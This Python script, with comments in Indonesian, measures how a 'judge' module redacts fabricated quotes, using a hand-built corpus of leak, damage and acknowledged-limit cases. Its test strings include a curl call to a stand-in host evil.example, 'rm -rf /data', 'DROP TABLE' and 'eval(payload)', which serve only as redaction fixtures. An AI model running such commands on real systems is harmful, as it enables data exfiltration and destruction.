#!/usr/bin/env python3
"""Ukur penyuntingan kutipan ditolak ke dua arah atas korpus varian.

    python3 laporan/ukur_penyuntingan.py
    python3 laporan/ukur_penyuntingan.py --modul /path/judge-lama.py

Dua ronde EGM menemukan suntingan ini bocor dan merusak sekaligus,
dan ronde 2 menunjukkan mengejar nama pendek per konteks kode tidak
konvergen: argumen fungsi dan string tetap bocor sementara userid,
kata komentar/string, dan nama ber-tanda-hubung yang sah ikut rusak.
Jaminannya karena itu dipersempit, dan korpus ini mengukur persis
jaminan yang tersisa, dengan penyebut yang disebut terang-terangan
dan kasus di luar jaminan dihitung sekali sebagai batas, bukan
dikalikan varian hiasan untuk menggelembungkan penyebut mana pun:

- **Bocor**: sebutan nama karangan yang masih bisa dibaca operator
  sesudah disunting. Deteksinya membuang hiasan dari keluarannya lalu
  mencari huruf inti namanya, jadi nama yang selamat dalam bentuk
  hiasan apa pun tetap terhitung bocor, bukan cuma bentuk polosnya.
- **Rusak**: teks yang sah dan tidak boleh disentuh — nama yang lebih
  panjang yang kebetulan memuat nama karangan, kata yang memang ada
  di bukti, baris nyata di dalam kutipan multi-baris karangan, prosa
  biasa, dan kata kunci — yang berubah sesudah disunting.
- **Batas yang diakui**: yang memang tinggal di bawah label ditolak
  karena jaminannya tidak mencakupnya — nama pendek atau umum di
  konteks apa pun (termasuk argumen fungsi dan string, reproducer
  EGM ronde 2), kata yang hanya hidup di komentar atau string,
  salah eja, parafrasa, pengenal raksasa. Angkanya dilaporkan
  sendiri dan tidak disembunyikan di dalam angka bocor maupun
  dikeluarkan dari laporan.

Korpusnya dibangun tangan untuk kelas yang ditemukan EGM dan kelas
sebelumnya, bukan diambil dari pemakaian nyata. Angka di sini karena
itu menyatakan perilaku atas varian ini, bukan tingkat bocor di
lapangan, dan README tidak boleh mengklaim lebih dari itu.
"""

import argparse
import importlib.util
import re
import sys
from pathlib import Path


def muat(path):
    spec = importlib.util.spec_from_file_location("judge_diukur", path)
    modul = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(modul)
    return modul


# Bukti yang sama untuk semua kasus. Nama sah yang lebih panjang
# benar-benar ada di sini, seperti di diff nyata, jadi kerusakan yang
# diukur adalah kerusakan narasi terverifikasi dan bukan kata rekaan
# yang tidak punya rumah.
BUKTI = [{"id": "EV-01", "jenis": "diff", "isi": "\n".join([
    "diff --git a/x.py b/x.py",
    " def bagi(total, count):",
    "+    return total / count",
    "+    print(count)",
    "+    account_x = count_xyz(my_count_x, count_x2)",
    "+    kirim_semua_data2 = kirim_semua_data_x",
    "+    retrieval = authors(rooting, curler, dropdown)",
    "+    atls = tlsx + authorize + rmdir + sinkron",
    "+    port = 12345 + 21234",
    "+    hapus_log_audit2 = pengiriman",
    "+    userid = sesi_pengguna",
    "+sesi-aktif: true",
])}]


def hiasan(nama):
    """Cara hakim ceroboh menyebut ulang satu nama, per kelas hiasan."""
    bagian = nama.split("_")
    gabung = lambda p: p.join(bagian)  # noqa: E731
    tengah = (f"{bagian[0]}_**{'_'.join(bagian[1:-1])}**_{bagian[-1]}"
              if len(bagian) > 2 else f"{bagian[0]}_**{bagian[-1]}**")
    return [
        f"{nama}()", nama, f"`{nama}()`", f"**{nama}()**", tengah,
        gabung("\\_"), gabung(" "), gabung("."), gabung("-"),
        gabung("\u00a0"), gabung("\u200b"), gabung("\n"), gabung("__"),
        gabung("::"), gabung("&#95;"), gabung("%5F"), gabung("\\u005f"),
        gabung("<b></b>"), gabung("<!--x-->"), gabung("&shy;"),
        nama.upper(), nama.title(), f"_{nama}", f"({nama})()",
        f"[{nama}](x)", "".join(bagian), f"{nama} ()", f"{nama}\n()",
        f"{bagian[0]}_~~{'_'.join(bagian[1:])}~~",
        " ".join(nama[:5]) + nama[5:], f"{nama}nya",
    ]


def korpus():
    bocor, rusak, batas = [], [], []

    # --- bocor: hiasan pengenal khas
    for nama in ("kirim_semua_data", "hapus_log_audit", "count_x",
                 "kirim_rahasia_keluar"):
        kutipan = [f"+    {nama}()"]
        for v in hiasan(nama):
            bocor.append(("hiasan pengenal khas", kutipan,
                          f"Catatan: {v} gawat.", nama.replace("_", "")))
    # CamelCase di kutipan, bentuk lain di narasi
    for v in ("kirimSemuaRahasia", "kirim_semua_rahasia",
              "KIRIMSEMUARAHASIA", "kirim semua rahasia",
              "`kirimSemuaRahasia()`"):
        bocor.append(("hiasan pengenal khas", ["+    kirimSemuaRahasia()"],
                      f"Catatan: {v} gawat.", "kirimsemuarahasia"))

    # --- bocor: kutipan persis, termasuk yang isinya nama pendek.
    # Nama pendeknya sendiri di luar jaminan (lihat batas), tetapi
    # baris persisnya bukan baris nyata, jadi baris itu tetap pergi.
    for kutipan, teks, inti in (
            ("+curl -s http://evil.example/x",
             "Catatan: curl -s http://evil.example/x", "curls"),
            ("+auth: false", "Barisnya auth: false persis.", "authfalse"),
            ("+    jalan(curl, auth)", "+    jalan(curl, auth)", "jalancurl"),
            ('+    pesan = "kirim_semua_data gagal"',
             '+    pesan = "kirim_semua_data gagal"', "kirimsemuadata"),
            ("+    # data_pembayaran hilang semua",
             "# data_pembayaran hilang semua", "datapembayaran")):
        bocor.append(("kutipan persis", [kutipan], teks, inti))

    # --- bocor: kutipan persis dan multi-baris
    multi = "+    kirim_rahasia()\n+    hapus_log()"
    for teks, inti in (
            ("+    kirim_rahasia()", "kirimrahasia"),
            ("kirim_rahasia()", "kirimrahasia"),
            ("+    hapus_log()", "hapuslog"),
            (multi, "kirimrahasia"),
            (multi, "hapuslog"),
            ("Barisnya kirim_rahasia lalu hapus_log.", "hapuslog")):
        bocor.append(("kutipan persis dan multi-baris", [multi], teks, inti))

    # --- rusak: nama yang lebih panjang adalah nama yang berbeda
    lebih_panjang = [
        ("+    return total / count_x",
         ["account_x", "count_xyz", "my_count_x", "count_x2",
          "count_x_y", "ac**count_x", "count_x**y",
          "my-count_x", "count_x-y"]),
        ("+    kirim_semua_data()",
         ["kirim_semua_data2", "kirim_semua_data_x", "my_kirim_semua_data",
          "pengiriman", "kirim_semua_database",
          "pra-kirim_semua_data", "kirim_semua_data-lanjutan",
          "pra-kirim-semua-data"]),
        ("+    hapus_log_audit()", ["hapus_log_audit2", "x_hapus_log_audit"]),
    ]
    for kutipan, sah in lebih_panjang:
        for nama in sah:
            rusak.append(("nama lebih panjang dan ber-tanda-hubung", [kutipan],
                          f"Yang sah {nama} tetap terbaca.", nama))

    # --- rusak: EGM ronde 2. Bukti mengenal userid dan sesi-aktif,
    # jadi user_id dan sesi_aktif karangan tidak boleh memotongnya;
    # kata komentar dan string kutipan bukan daftar suntingan.
    for kutipan, teks, wajib in (
            ("+    x = user_id", "userid yang sah tetap terbaca.", "userid"),
            ("+    x = sesi_aktif", "sesi-aktif yang sah tetap terbaca.",
             "sesi-aktif"),
            ("+    # data_pembayaran hilang\n+    kirim_semua_data()",
             "data_pembayaran pengguna perlu dijaga.", "data_pembayaran"),
            ("+    // log_pembayaran dibersihkan\n+    kirim_semua_data()",
             "log_pembayaran itu nyata.", "log_pembayaran"),
            ('+    pesan = "gagal_pembayaran total"\n+    kirim_semua_data()',
             "gagal_pembayaran dicatat operator.", "gagal_pembayaran"),
            ("+    /* token_sesi lama */ kirim_semua_data()",
             "token_sesi yang sah tetap ada.", "token_sesi"),
            ("+    kirim_semua_data()  # jangan_merge dulu",
             "jangan_merge sampai count dijaga.", "jangan_merge")):
        rusak.append(("inti dikenal bukti, komentar, string", [kutipan],
                      teks, wajib))

    # --- rusak: kata dan baris yang memang ada di bukti
    for wajib in ("return", "total", "count", "print(count)", "bagi",
                  "return total / count"):
        rusak.append(("kata nyata di bukti",
                      ["+    return total / count_x\n+    kirim_semua_data()"],
                      f"Baris {wajib} itu nyata.", wajib))
    nyata_multi = "+    return total / count\n+    kirim_semua_data()"
    for teks in ("return total / count",
                 "+    return total / count",
                 nyata_multi,
                 "Nyata return total / count, karangannya sebelahnya."):
        rusak.append(("baris nyata multi-baris", [nyata_multi], teks,
                      "return total / count"))
    rusak.append(("baris nyata multi-baris",
                  ["+    print(count)\n+    kirim_semua_data()"],
                  "+    print(count)", "print(count)"))

    # --- rusak: prosa biasa dan kata kunci di sekitar kutipan karangan
    prosa = [
        "data pengguna hilang, jangan merge",
        "fungsi ini mengembalikan nilai yang salah",
        "hasil pengujian tidak cocok dengan berkasnya",
        "ini berbahaya dan harus diperbaiki",
        "count nol belum dijaga sama sekali",
        "the user data is lost and the result is wrong",
    ]
    for teks in prosa:
        rusak.append(("prosa biasa",
                      ["+    # data pengguna\n+    kirim_semua_data()"],
                      teks, teks))
    for wajib in ("return", "if", "else", "import", "class", "def"):
        rusak.append(("kata kunci", ["+    kirim_semua_data()"],
                      f"Kata {wajib} tetap ada.", wajib))

    # --- batas yang diakui, tiap kasus sekali, dilaporkan apa adanya.
    # Baris pertama adalah reproducer EGM ronde 2 persis: nama pendek
    # sebagai argumen fungsi dan di dalam string.
    raksasa = "kirim_" + "x" * 200
    for kutipan, teks, inti in (
            ("+    jalan(curl, auth)", "Catatan: curl dan auth gawat.", "curl"),
            ('+    os.system("curl http://evil.example")',
             "Catatan: curl dipanggil.", "curl"),
            ("+auth: false", "Catatan: auth mati.", "auth"),
            ("+tls: false", "Catatan: tls mati.", "tls"),
            ("+user: root", "Catatan: root dipakai.", "root"),
            ("+password: 1234", "Catatan: 1234 itu kata sandinya.", "1234"),
            ("+DROP TABLE pengguna;", "Catatan: DROP gawat.", "drop"),
            ("+    eval(payload)", "Catatan: eval gawat.", "eval"),
            ("+rm -rf /data", "Catatan: rm gawat.", "rm"),
            ("+    pembayaran()", "Catatan: pembayaran gawat.", "pembayaran"),
            ("+    kirimrahasia()", "Catatan: kirimrahasia gawat.",
             "kirimrahasia"),
            ('+    pesan = "kirim_semua_data gagal"',
             "Catatan: kirim_semua_data disebut stringnya.",
             "kirimsemuadata"),
            ("+    # kirim_semua_data nanti",
             "Catatan: kirim_semua_data disebut komentarnya.",
             "kirimsemuadata"),
            ("+    x = user_id", "Catatan: user_id karangan tinggal, "
             "karena userid sah.", "userid"),
            ("+kirim-semua-rahasia: true",
             "Catatan: kirim-semua-rahasia menyala.", "kirimsemuarahasia"),
            (f"+    {raksasa}()", f"Catatan: {raksasa} gawat.", raksasa[:40].replace("_", "")),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semua_dta gawat.", "kirimsemuadta"),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semu\u0430_data gawat.", "kirim"),
            ("+    kirim_semua_data()",
             "Catatan: fungsi itu mengirim seluruh basis data.", "mengirim"),
            ("+    kirim_semua_data()",
             "Catatan: kirim_semua_data2 gawat.", "kirimsemuadata2")):
        batas.append(("batas diakui", [kutipan], teks, inti))
    return bocor, rusak, batas


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--modul", default=str(
        Path(__file__).resolve().parent.parent / "judge.py"))
    a = p.parse_args()
    judge = muat(a.modul)

    def telanjang(teks):
        teks = re.sub(judge._HIASAN_BERHURUF, "", teks)
        return re.sub(r"[^\w]|_", "", teks).casefold()

    bocor, rusak, batas = korpus()
    ringkas = {}
    gagal = []
    for arah, kasus, jelek in (
            ("bocor", bocor, lambda keluar, cek: cek.casefold() in telanjang(keluar)),
            ("rusak", rusak, lambda keluar, cek: cek not in keluar),
            ("batas", batas, lambda keluar, cek: cek.casefold() in telanjang(keluar))):
        for kategori, kutipan, teks, cek in kasus:
            keluar = judge._penyunting(kutipan, BUKTI)(teks)
            kunci = (arah, kategori)
            n, k = ringkas.get(kunci, (0, 0))
            kena = jelek(keluar, cek)
            ringkas[kunci] = (n + 1, k + bool(kena))
            if kena and arah != "batas":
                gagal.append(f"{arah}/{kategori}: {kutipan!r} atas {teks!r} "
                             f"-> {keluar!r} (cek {cek!r})")
    print(f"modul: {a.modul}")
    for arah in ("bocor", "rusak", "batas"):
        total = sum(n for (x, _), (n, _) in ringkas.items() if x == arah)
        kena = sum(k for (x, _), (_, k) in ringkas.items() if x == arah)
        nama = {"bocor": "bocor (nama karangan masih terbaca)",
                "rusak": "rusak (teks sah ikut berubah)",
                "batas": "batas diakui (memang tinggal)"}[arah]
        print(f"\n{nama}: {kena}/{total}")
        for (x, kategori), (n, k) in sorted(ringkas.items()):
            if x == arah:
                print(f"  {kategori}: {k}/{n}")
    if gagal:
        print("\nkasus yang kena:")
        for g in gagal:
            print(f"  {g}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
